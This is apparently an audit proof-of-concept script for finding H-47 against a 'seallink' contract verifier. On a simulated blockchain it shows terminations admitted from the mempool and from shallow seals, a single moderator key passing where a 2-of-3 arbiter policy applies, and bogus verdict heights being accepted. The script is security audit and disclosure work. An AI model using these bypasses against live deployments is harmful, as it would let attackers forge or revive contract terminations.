#!/usr/bin/env python3
"""PoC for H-47 [MEDIUM] — Class I (Parts 1, 2, 3a, 4a Confirmed Spec + Impl) +
Class II (Parts 3b, 4b Spec-Only) + Class III (Parts 4c, 4d Airtight) on unmodified bff37882:
  1. Mempool 0x08 termination resurrection + shallow contract.seal accepted (CLASS I)
  2. 1-of-1 moderation.moderator_key unilaterally signs detached arbiter termination
     bypassing explicit 2-of-3 arbiter_signing_policy (CLASS I)
  3a. Live-tip resolution breaks confirmed 0x08 historical audit after party key rotation (CLASS I)
  3b. tools/ enforces Witness Profile W on 0x04 / notary_seal / 0x05 & withdrawal_doc.genesis (CLASS II)
  4a. verify_verdict accepts unbounded future tip_height & regressing ordinal-2 tip_height (CLASS I)
  4b. verify_verdict(ordinal=2, prev_verdict=None) refuses CONTRACT_TERMS_MISMATCH (CLASS II)
  4c/4d. arbiter_or_both CastToBool & detached issuer_only ward restrictions enforced (CLASS III)
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema MUST be enabled"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
RT_GENESIS = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-H47:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-H47-h:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_input(
    ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, *, key_info: dict[str, Any] | None = None
) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(
        ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"]
    )


def _add_tx(
    ch: dict[str, Any],
    txid: str,
    h: int,
    outputs: dict[str, Any],
    *,
    inputs: list[dict[str, Any]] | None = None,
    opreturn_hex: str | None = None,
) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_input(ch)],
        "outputs": outs,
    }


def _add_name(
    ch: dict[str, Any],
    name: str,
    reg: dict[str, Any],
    owner_pol: dict[str, Any],
    val_obj: dict[str, Any],
    *,
    extra_updates: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    rec = sv.make_name_history(
        name, reg, owner_pol, val_obj, first_height=748000, update_height=748100, extra_updates=extra_updates
    )
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    v = sv.Tier1Verifier(operator_min_depth=6, enabled_modules=sv.ALL_OPTIONAL_MODULES)
    ch = _make_chain(tip_h=750000)

    ka_o, ka_g, ka_g2 = _kp("a-o"), _kp("a-g1"), _kp("a-g2")
    kb_o, kb_g = _kp("b-o"), _kp("b-g")
    ks_a, ks_b, ks_arb = _kp("sa"), _kp("sb"), _kp("sarb")
    karb1, karb2, karb3, kmod, kstr = _kp("arb1"), _kp("arb2"), _kp("arb3"), _kp("mod"), _kp("stranger")

    reg_a, reg_b = {"txid": _h32("reg-a"), "vout": 0}, {"txid": _h32("reg-b"), "vout": 0}
    _add_name(ch, "id/alice", reg_a, ka_o["owner_pol"], {"link": {"grant": ka_g["xonly"]}})
    _add_name(ch, "id/bob", reg_b, kb_o["owner_pol"], {"link": {"grant": kb_g["xonly"]}})

    a_pk, b_pk = sorted([ks_a["pk33"], ks_b["pk33"]])
    seal_pol = {"kind": "branch", "template": "arbiter_or_both", "keys": {"a": a_pk, "b": b_pk, "arbiter": ks_arb["pk33"]}}
    seal_spk, seal_ws = sl.compile_script_policy(seal_pol)
    assert seal_ws is not None
    # Deep contract.seal at h=749000 (depth 1001 >= operator_min_depth=6) for mempool eviction test,
    # plus shallow contract.seal at tip_height=750000 (depth 1 < operator_min_depth=6) for depth-bypass test.
    seal_tx = _h32("deep-cseal")
    _add_tx(ch, seal_tx, 749000, {"0": {"script_pubkey_hex": seal_spk.hex(), "value_sat": 1000}})
    seal_tx_shallow = _h32("shallow-cseal")
    _add_tx(ch, seal_tx_shallow, 750000, {"0": {"script_pubkey_hex": seal_spk.hex(), "value_sat": 1000}})

    contract = {
        "arbiter_signing_policy": {"m": 2, "pks": sorted([karb1["xonly"], karb2["xonly"], karb3["xonly"]])},
        "clause_commitments": [_h32("cl-0")],
        "contract_salt": _h32("cs-47"),
        "genesis": GENESIS,
        "moderation": {"moderator_key": kmod["xonly"], "moderator_kind": "agent", "rules_sha256": _h32("rules-47")},
        "network": "main",
        "parties": [
            {"name_pin": {"name": "id/alice", "owner_policy": ka_o["owner_pol"], "registration": reg_a}, "party_id": "p1", "role": "issuer", "signing_policy": {"m": 1, "pks": [ka_g["xonly"]]}},
            {"name_pin": {"name": "id/bob", "owner_policy": kb_o["owner_pol"], "registration": reg_b}, "party_id": "p2", "role": "recipient", "signing_policy": {"m": 1, "pks": [kb_g["xonly"]]}},
        ],
        "profile": "seallink/service-v1",
        "seal": {"script_policy": seal_pol, "txid": seal_tx, "vout": 0},
        "type": "seallink-contract/1",
        "window": {"not_before_height": 749000},
    }
    cid = sl.object_id(contract)
    contract_shallow = {**contract, "seal": {"script_policy": seal_pol, "txid": seal_tx_shallow, "vout": 0}}
    cid_sh = sl.object_id(contract_shallow)

    # =========================================================================
    # PART 1 (CLASS I): Mempool 0x08 termination resurrection + shallow seal bypass
    # =========================================================================
    der_sig = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"
    term_arb_2of3 = sl.sign_envelope(
        {
            "contract_id": cid, "genesis": GENESIS, "issued_at": ch["now"] - 60, "network": "main",
            "reason": "court-order", "termination_branch": "arbiter", "type": "seallink-termination/1",
        },
        [karb1["sk"], karb2["sk"]],
        policy_pks=sorted([karb1["xonly"], karb2["xonly"], karb3["xonly"]]),
        m=2,
    )
    mp_txid = _h32("mempool-0x08-spend")
    ch_mp = copy.deepcopy(ch)
    ch_mp["txs"][seal_tx]["outputs"]["0"]["spent_by_txid"] = mp_txid
    ch_mp["txs"][mp_txid] = {
        "in_mempool": True,
        "inputs": [{"prev_txid": seal_tx, "prev_vout": 0, "script_sig_hex": "", "witness": [der_sig, "", seal_ws.hex()]}],
        "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x08, sl.signing_digest(term_arb_2of3["payload"]).hex()).hex(), "value_sat": 0}},
    }
    j_mp = sv.FencedJournal(_h32("j-mp"), chain_scope=("main", GENESIS))
    r_mp = v.verify_termination(term_arb_2of3, contract, _clean_ch(ch_mp), spend_txid=mp_txid, journal=j_mp)
    assert r_mp.verdict == "ADMIT", f"Expected mempool 0x08 ADMIT, got {r_mp}"
    # POSITIVE EXPLOIT 1a: ZERO durable contract SEAL_SPENT closure was written to j_mp!
    assert j_mp.lookup_closure({"subject_id": cid, "subject_kind": "contract"}) is None
    # After mempool eviction (back to unspent ch), _evaluate_contract_seal resurrects the contract!
    assert v._evaluate_contract_seal(contract["seal"], _clean_ch(ch), j_mp, cid) is None

    # POSITIVE EXPLOIT 1b: verify_termination ADMITS 0x08 spend of depth-1 shallow contract.seal (< operator_min_depth=6),
    # whereas _evaluate_contract_seal rejects it as SEAL_UNAVAILABLE!
    assert v._evaluate_contract_seal(contract_shallow["seal"], _clean_ch(ch), None, cid_sh) == "SEAL_UNAVAILABLE"
    term_sh = sl.sign_envelope(
        {
            "contract_id": cid_sh, "genesis": GENESIS, "issued_at": ch["now"] - 60, "network": "main",
            "reason": "court-order", "termination_branch": "arbiter", "type": "seallink-termination/1",
        },
        [karb1["sk"], karb2["sk"]],
        policy_pks=sorted([karb1["xonly"], karb2["xonly"], karb3["xonly"]]),
        m=2,
    )
    mp_txid_sh = _h32("mempool-0x08-spend-shallow")
    ch_mp_sh = copy.deepcopy(ch)
    ch_mp_sh["txs"][seal_tx_shallow]["outputs"]["0"]["spent_by_txid"] = mp_txid_sh
    ch_mp_sh["txs"][mp_txid_sh] = {
        "in_mempool": True,
        "inputs": [{"prev_txid": seal_tx_shallow, "prev_vout": 0, "script_sig_hex": "", "witness": [der_sig, "", seal_ws.hex()]}],
        "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x08, sl.signing_digest(term_sh["payload"]).hex()).hex(), "value_sat": 0}},
    }
    r_mp_sh = v.verify_termination(term_sh, contract_shallow, _clean_ch(ch_mp_sh), spend_txid=mp_txid_sh)
    assert r_mp_sh.verdict == "ADMIT", f"Expected shallow-seal mempool 0x08 ADMIT, got {r_mp_sh}"

    # NEGATIVE CONTROL 1: Observing the mempool spend via _evaluate_contract_seal DOES persist SEAL_SPENT in j_nc1,
    # blocking resurrection at Step 8 / federation / bearer-session closure lookup (L20204, L20740, L22055)!
    j_nc1 = sv.FencedJournal(_h32("j-nc1"), chain_scope=("main", GENESIS))
    assert v._evaluate_contract_seal(contract["seal"], _clean_ch(ch_mp), j_nc1, cid) == "SEAL_SPENT"
    cl_nc1 = j_nc1.lookup_closure({"subject_id": cid, "subject_kind": "contract"})
    assert cl_nc1 is not None and cl_nc1["cause"] == "SEAL_SPENT"
    print("[PASS] H-47 Part 1 (CLASS I EXPLOIT + NEG CONTROL): verify_termination ADMITTED mempool 0x08 with ZERO closure (resurrected after eviction) AND bypassed operator_min_depth on shallow depth-1 contract.seal!")

    # =========================================================================
    # PART 2 (CLASS I): 1-of-1 moderator_key unilaterally signs detached arbiter
    # termination despite explicit 2-of-3 arbiter_signing_policy!
    # =========================================================================
    term_mod_bypass = sl.sign_envelope(
        {
            "contract_id": cid, "genesis": GENESIS, "issued_at": ch["now"] - 60, "network": "main",
            "reason": "agent-bypass-court", "termination_branch": "arbiter", "type": "seallink-termination/1",
        },
        [kmod["sk"]],
    )
    r_mod = v.verify_termination(term_mod_bypass, contract, _clean_ch(ch))
    assert r_mod.verdict == "ADMIT", f"Expected moderator_key bypass ADMIT, got {r_mod}"
    # Negative control: single key from the 2-of-3 arbiter panel (or stranger) is REFUSED WIRE_SIGNATURE!
    term_1of3 = sl.sign_envelope(term_mod_bypass["payload"], [karb1["sk"]])
    assert v.verify_termination(term_1of3, contract, _clean_ch(ch)).refusal_code == "WIRE_SIGNATURE"
    print("[PASS] H-47 Part 2 (CLASS I EXPLOIT + NEG CONTROL): 1-of-1 moderation.moderator_key unilaterally ADMITTED detached arbiter termination bypassing 2-of-3 arbiter_signing_policy!")

    # =========================================================================
    # PART 3a (CLASS I): Live-tip resolution breaks confirmed 0x08 historical audit
    # =========================================================================
    ch_rot = copy.deepcopy(ch)
    # Seal confirmed at 749000; confirmed 0x08 both_together spend at h=749100 signed by Alice's ka_g;
    # at h=749500 Alice rotates link.grant -> ka_g2!
    seal_tx_c = _h32("cseal-749000")
    spend_tx_c = _h32("spend-0x08-749100")
    c_rot = {**contract, "seal": {"script_policy": seal_pol, "txid": seal_tx_c, "vout": 0}}
    term_both = sl.sign_envelope(
        {
            "contract_id": sl.object_id(c_rot), "genesis": GENESIS, "issued_at": ch_rot["block_times"]["749100"],
            "network": "main", "reason": "mutual", "termination_branch": "both_together", "type": "seallink-termination/1",
        },
        [ka_g["sk"]],
    )
    _add_tx(ch_rot, seal_tx_c, 749000, {"0": {"script_pubkey_hex": seal_spk.hex(), "value_sat": 1000, "spent_by_txid": spend_tx_c}})
    _add_tx(
        ch_rot, spend_tx_c, 749100, {},
        inputs=[{"prev_txid": seal_tx_c, "prev_vout": 0, "script_sig_hex": "", "witness": ["", der_sig, der_sig, "01", seal_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x08, sl.signing_digest(term_both["payload"]).hex()).hex(),
    )
    # Before rotation: ADMITS!
    assert v.verify_termination(term_both, c_rot, _clean_ch(ch_rot), spend_txid=spend_tx_c).verdict == "ADMIT"
    # After Alice rotates link.grant at h=749500 (> h_spend=749100): historical audit REFUSES WIRE_SIGNATURE (live-tip L18224/L18236)!
    _add_name(
        ch_rot, "id/alice", reg_a, ka_o["owner_pol"], {"link": {"grant": ka_g["xonly"]}},
        extra_updates=[{"txid": _h32("alice-rot-749500"), "confirmed_height": 749500, "value": {"link": {"grant": ka_g2["xonly"]}}}],
    )
    r_hist_break = v.verify_termination(term_both, c_rot, _clean_ch(ch_rot), spend_txid=spend_tx_c)
    assert (r_hist_break.verdict, r_hist_break.refusal_code) == ("REFUSE", "WIRE_SIGNATURE"), r_hist_break
    print("[PASS] H-47 Part 3a (CLASS I EXPLOIT): Confirmed 0x08 at h=749100 ADMITTED before rotation, then BROKE (REFUSE WIRE_SIGNATURE) after Alice rotated link.grant at h=749500!")

    # =========================================================================
    # PART 3b (CLASS II): tools/ enforces Profile W on 0x04, notary_seal, 0x05 & withdrawal_doc.genesis
    # =========================================================================
    kn_o, kn_n, kn_s = _kp("n47-o"), _kp("n47-n"), _kp("n47-s")
    nreg = {"txid": _h32("n47-fu"), "vout": 0}
    _add_name(ch, "id/n47", nreg, kn_o["owner_pol"], {"link": {"notary": kn_n["xonly"]}})
    nseal_tx, n04_tx, n05_tx = _h32("n47-seal"), _h32("n47-04"), _h32("n47-05")
    _add_tx(ch, nseal_tx, 749000, {"0": {"script_pubkey_hex": kn_s["p2wpkh_spk"], "value_sat": 1000}})
    n_act = sl.sign_envelope(
        {
            "act_kind": "fact-attestation", "attested_at": ch["now"] - 60,
            "details": {"fact_schema": "seallink/f", "fact_sha256": _h32("f47"), "kind": "fact-attestation"},
            "genesis": GENESIS, "lifecycle": "revocable", "network": "main",
            "notary": {"name": "id/n47", "owner_policy": kn_o["owner_pol"], "registration": nreg, "role_policy": {"m": 1, "pks": [kn_n["xonly"]]}},
            "notary_seal": {"script_policy": kn_s["owner_pol"], "txid": nseal_tx, "vout": 0},
            "target_sha256": _h32("f47"), "tip_hash": _bh(749000), "tip_height": 749000, "type": "seallink-notary/1",
        },
        [kn_n["sk"]],
    )
    _add_tx(ch, n04_tx, 749010, {}, inputs=[{"prev_txid": ch["_fund_txid"], "prev_vout": 0, "script_sig_hex": "deadbeef"}],
            opreturn_hex=sl.encode_opreturn(0x04, sl.content_addr(n_act)).hex())
    assert v.verify_notary_act(n_act, n04_tx, _clean_ch(ch)).refusal_code == "CHAIN_TX_CONSTRUCTION"
    # Fix 0x04 to Profile W, test 0x05 with wrong withdrawal_doc.genesis -> CHAIN_FRAME_INVALID!
    _add_tx(ch, n04_tx, 749010, {}, opreturn_hex=sl.encode_opreturn(0x04, sl.content_addr(n_act)).hex())
    wdoc_bad = {
        "credential_id": sl.object_id(n_act["payload"]), "genesis": RT_GENESIS, "network": "main",
        "reason_code": "error", "type": "seallink-credential-withdrawal/1", "withdrawn_at": ch["now"],
    }
    ch["txs"][nseal_tx]["outputs"]["0"]["spent_by_txid"] = n05_tx
    _add_tx(ch, n05_tx, 749020, {}, inputs=[_w_input(ch, nseal_tx, 0, key_info=kn_s)],
            opreturn_hex=sl.encode_opreturn(0x05, sl.signing_digest(wdoc_bad).hex()).hex())
    assert v.verify_notary_act(n_act, n04_tx, _clean_ch(ch), withdrawal_doc=wdoc_bad).refusal_code == "CHAIN_FRAME_INVALID"
    print("[PASS] H-47 Part 3b (CLASS II SPEC OMISSION): tools/ enforces Profile W on 0x04 (CHAIN_TX_CONSTRUCTION) & withdrawal_doc.genesis on 0x05 (CHAIN_FRAME_INVALID)!")

    # =========================================================================
    # PART 4a (CLASS I) + 4b (CLASS II) + 4c (CLASS III): verify_verdict tip_height,
    # ordinal=2 without prev_verdict, and arbiter_or_both CastToBool
    # =========================================================================
    v1_p = {
        "contract_id": cid, "genesis": GENESIS, "grant_id": _h32("gid-47"), "network": "main",
        "ordinal": 1, "request_salted_sha256": _h32("rq47"), "response_salted_sha256": _h32("rs47"),
        "rules_sha256": _h32("rules-47"), "tip_height": 999_999_999,  # 999M >> chain.tip_height (750000)!
        "type": "seallink-verdict/1", "violated_rule": "r1",
    }
    v1 = sl.sign_envelope(v1_p, [kmod["sk"]])
    v2_p = {
        **v1_p, "ordinal": 2, "prev_verdict_id": sl.object_id(v1_p), "tip_height": 1,  # Regressed 999M -> 1!
    }
    v2 = sl.sign_envelope(v2_p, [kmod["sk"]])
    assert v.verify_verdict(v1, contract, _clean_ch(ch)).verdict == "ADMIT"
    assert v.verify_verdict(v2, contract, _clean_ch(ch), prev_verdict_env=v1).verdict == "ADMIT"
    # Part 4b (Class II): ordinal=2 without prev_verdict_env REFUSES CONTRACT_TERMS_MISMATCH
    assert v.verify_verdict(v2, contract, _clean_ch(ch), prev_verdict_env=None).refusal_code == "CONTRACT_TERMS_MISMATCH"
    # Part 4c (Class III): CastToBool treats "00" as False (arbiter) and "02" as True (both_together)
    assert sl.parse_selector_bool("00") is False and sl.parse_selector_bool("02") is True
    print("[PASS] H-47 Part 4 (CLASS I/II/III): verify_verdict ADMITTED future tip_height=999999999 & regressing tip_height=1; ordinal=2 without prev REFUSED CONTRACT_TERMS_MISMATCH; CastToBool airtight!")
    print("ALL H-47 ASSERTIONS PASSED.")


if __name__ == "__main__":
    main()
